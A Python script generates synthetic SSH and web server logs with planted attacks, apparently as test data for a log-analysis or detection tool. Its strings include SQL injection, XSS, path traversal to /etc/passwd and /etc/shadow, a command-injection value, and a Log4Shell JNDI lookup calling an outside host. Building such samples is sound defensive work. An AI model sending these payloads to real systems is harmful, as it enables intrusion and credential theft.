"""Generate realistic sample logs with attacks hidden inside normal traffic.

    python samples/generate_samples.py

Writes samples/auth.log and samples/access.log covering one day. All
attacker addresses come from the ranges reserved for documentation
(192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24), so they belong to nobody.

What's hidden in the data:
  auth.log
    * 203.0.113.45   - SSH brute force against root (high)
    * 198.51.100.23  - password spraying across many usernames (medium)
    * 192.0.2.77     - brute force on 'deploy' that SUCCEEDS at 03:12 (critical + low)
    * 10.0.0.5       - an admin logging in directly as root (medium)
  access.log
    * 203.0.113.99   - gobuster directory brute-forcing (medium x2)
    * 198.51.100.150 - sqlmap SQL injection + Log4Shell probe (high + medium)
    * 192.0.2.200    - manual attacks; one path traversal returns 200 (high)
    * 192.0.2.50     - request flood (low)
"""

from __future__ import annotations

import random
from datetime import datetime, timedelta
from pathlib import Path
from urllib.parse import quote

HERE = Path(__file__).parent
DAY = datetime(2026, 3, 14)
HOST = "web01"
rng = random.Random(1337)  # fixed seed: same output every run

BROWSERS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_6) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148",
]


def at(hour: int, minute: int = 0, second: int = 0) -> datetime:
    return DAY + timedelta(hours=hour, minutes=minute, seconds=second)


# --- auth.log ------------------------------------------------------------------------

def syslog(ts: datetime, proc: str, msg: str) -> tuple[datetime, str]:
    pid = rng.randint(1000, 65000)
    return ts, f"{ts:%b} {ts.day:>2} {ts:%H:%M:%S} {HOST} {proc}[{pid}]: {msg}"


def build_auth_log() -> list[str]:
    lines = []
    port = lambda: rng.randint(30000, 65000)  # noqa: E731

    # Normal activity: staff logging in during the working day, with the odd typo.
    staff = {"alice": "192.168.1.21", "bob": "192.168.1.34", "carol": "192.168.1.52"}
    for user, ip in staff.items():
        for _ in range(rng.randint(3, 5)):
            ts = at(rng.randint(8, 17), rng.randint(0, 59), rng.randint(0, 59))
            if rng.random() < 0.3:
                lines.append(syslog(ts, "sshd", f"Failed password for {user} from {ip} port {port()} ssh2"))
                ts += timedelta(seconds=rng.randint(4, 15))
                method = "password"
            else:
                method = "publickey"
            lines.append(syslog(ts, "sshd", f"Accepted {method} for {user} from {ip} port {port()} ssh2"))
            lines.append(syslog(ts, "sshd", f"pam_unix(sshd:session): session opened for user {user}(uid=1001) by (uid=0)"))
            lines.append(syslog(ts + timedelta(seconds=30), "sudo",
                                f"   {user} : TTY=pts/0 ; PWD=/home/{user} ; USER=root ; COMMAND=/usr/bin/systemctl status nginx"))

    # Background noise: cron jobs every 15 minutes.
    for minute in range(0, 24 * 60, 15):
        lines.append(syslog(at(0) + timedelta(minutes=minute), "CRON",
                            "pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)"))

    # Attack 1: brute force against root, ~3 attempts every 10 seconds for 4 minutes.
    ts = at(2, 14, 3)
    for i in range(70):
        lines.append(syslog(ts, "sshd", f"Failed password for root from 203.0.113.45 port {port()} ssh2"))
        if i % 10 == 9:
            lines.append(syslog(ts, "sshd", "message repeated 2 times: [ Failed password for root "
                                            f"from 203.0.113.45 port {port()} ssh2]"))
        ts += timedelta(seconds=rng.randint(2, 5))
    lines.append(syslog(ts, "sshd", "Disconnecting authenticating user root 203.0.113.45 port 41022: "
                                    "Too many authentication failures [preauth]"))

    # Attack 2: password spraying - one or two guesses for each of many usernames.
    ts = at(11, 40, 0)
    for user in ["admin", "test", "oracle", "ubuntu", "postgres", "git", "pi", "user",
                 "ftpuser", "support", "guest", "jenkins"]:
        for _ in range(rng.randint(1, 2)):
            p = port()
            lines.append(syslog(ts, "sshd", f"Invalid user {user} from 198.51.100.23 port {p}"))
            lines.append(syslog(ts + timedelta(seconds=2), "sshd",
                                f"Failed password for invalid user {user} from 198.51.100.23 port {p} ssh2"))
            ts += timedelta(seconds=rng.randint(20, 60))

    # Attack 3: brute force against 'deploy' that eventually gets in, at 3 a.m.
    ts = at(3, 2, 11)
    for _ in range(14):
        lines.append(syslog(ts, "sshd", f"Failed password for deploy from 192.0.2.77 port {port()} ssh2"))
        ts += timedelta(seconds=rng.randint(20, 50))
    lines.append(syslog(at(3, 12, 45), "sshd", f"Accepted password for deploy from 192.0.2.77 port {port()} ssh2"))
    lines.append(syslog(at(3, 12, 45), "sshd",
                        "pam_unix(sshd:session): session opened for user deploy(uid=1005) by (uid=0)"))

    # Risky practice: an admin logging in directly as root.
    lines.append(syslog(at(16, 5, 12), "sshd", f"Accepted publickey for root from 10.0.0.5 port {port()} ssh2"))

    return [line for _, line in sorted(lines, key=lambda x: x[0])]


# --- access.log ----------------------------------------------------------------------

def access(ts: datetime, ip: str, method: str, path: str, status: int, ua: str,
           size: int | None = None) -> tuple[datetime, str]:
    size = size if size is not None else rng.randint(200, 25000)
    return ts, (f'{ip} - - [{ts:%d/%b/%Y:%H:%M:%S} +0000] "{method} {path} HTTP/1.1" '
                f'{status} {size} "-" "{ua}"')


def build_access_log() -> list[str]:
    lines = []
    pages = ["/", "/", "/about", "/products", "/products?id=3", "/products?id=7", "/contact",
             "/blog/securing-ssh", "/search?q=running+shoes", "/static/css/site.css",
             "/static/js/app.js", "/static/img/logo.png", "/favicon.ico", "/login"]

    # Normal visitors throughout the day.
    visitors = [f"172.16.{rng.randint(0, 30)}.{rng.randint(2, 250)}" for _ in range(45)]
    for _ in range(2400):
        ts = at(rng.choice([7, 8, 9, 10, 11, 12, 13, 14, 15, 16, 17, 18, 19, 20, 21, 22]),
                rng.randint(0, 59), rng.randint(0, 59))
        path = rng.choice(pages)
        status = rng.choices([200, 304, 404, 301], weights=[85, 10, 3, 2])[0]
        method = "POST" if path == "/login" and rng.random() < 0.4 else "GET"
        lines.append(access(ts, rng.choice(visitors), method, path, status, rng.choice(BROWSERS)))

    # Attack: gobuster guessing hidden paths from a wordlist.
    ts = at(13, 20, 0)
    words = ["admin", "backup", "old", "test", "dev", "staging", "api", "config", "uploads", "private",
             "secret", "db", "sql", "logs", "tmp", "cgi-bin", "phpmyadmin", "wp-admin", "manager",
             "console", "dashboard", "portal", "internal", "beta", "files", "data", "archive"]
    for word in words * 5:
        suffix = rng.choice(["", "/", ".php", ".zip", ".bak"])
        status = 301 if word == "admin" and suffix == "" else 404
        lines.append(access(ts, "203.0.113.99", "GET", f"/{word}{suffix}", status, "gobuster/3.6", 162))
        ts += timedelta(milliseconds=rng.randint(80, 250))

    # Attack: sqlmap testing the product page for SQL injection, plus a Log4Shell probe.
    ts = at(14, 2, 30)
    sqlmap_ua = "sqlmap/1.8.11#stable (https://sqlmap.org)"
    payloads = ["3'", "3 AND 1=1", "3' OR '1'='1", "3' OR '1'='1' -- ", "3 UNION SELECT NULL,NULL--",
                "3 UNION ALL SELECT username,password FROM users--", "3 AND SLEEP(5)",
                "3; DROP TABLE users--", "3 AND (SELECT * FROM information_schema.tables)"]
    for payload in payloads * 3:
        status = rng.choice([200, 500, 500])
        lines.append(access(ts, "198.51.100.150", "GET", f"/products?id={quote(payload)}", status, sqlmap_ua))
        ts += timedelta(seconds=rng.randint(1, 4))
    lines.append(access(ts + timedelta(minutes=3), "198.51.100.150", "GET", "/", 200,
                        "${jndi:ldap://198.51.100.150:1389/Exploit}"))

    # Attack: someone poking around by hand with a normal browser.
    ts = at(19, 47, 5)
    manual = [
        ("/search?q=" + quote("<script>alert(document.cookie)</script>"), 200),
        ("/search?q=" + quote('"><img src=x onerror=alert(1)>'), 200),
        ("/download?file=" + quote("../../../../etc/passwd"), 200),  # oops - this one worked
        ("/download?file=..%252f..%252f..%252fetc%252fshadow", 403),  # double-encoded
        ("/.env", 404), ("/.git/config", 404), ("/backup.sql", 404),
        ("/ping?host=" + quote("127.0.0.1; cat /etc/passwd"), 500),
    ]
    for path, status in manual:
        lines.append(access(ts, "192.0.2.200", "GET", path, status, BROWSERS[2]))
        ts += timedelta(seconds=rng.randint(10, 45))

    # Attack: one client hammering the home page.
    ts = at(21, 30, 0)
    for _ in range(450):
        lines.append(access(ts, "192.0.2.50", "GET", "/", 200, BROWSERS[0]))
        ts += timedelta(milliseconds=rng.randint(60, 140))

    # A port scanner speaking raw TLS to port 80 produces a malformed request line.
    lines.append((at(4, 44, 2), '203.0.113.200 - - [14/Mar/2026:04:44:02 +0000] '
                                '"\\x16\\x03\\x01\\x00\\xa5\\x01" 400 157 "-" "-"'))

    return [line for _, line in sorted(lines, key=lambda x: x[0])]


def main() -> None:
    for name, builder in [("auth.log", build_auth_log), ("access.log", build_access_log)]:
        content = builder()
        (HERE / name).write_text("\n".join(content) + "\n", encoding="utf-8")
        print(f"Wrote {HERE / name} ({len(content):,} lines)")


if __name__ == "__main__":
    main()
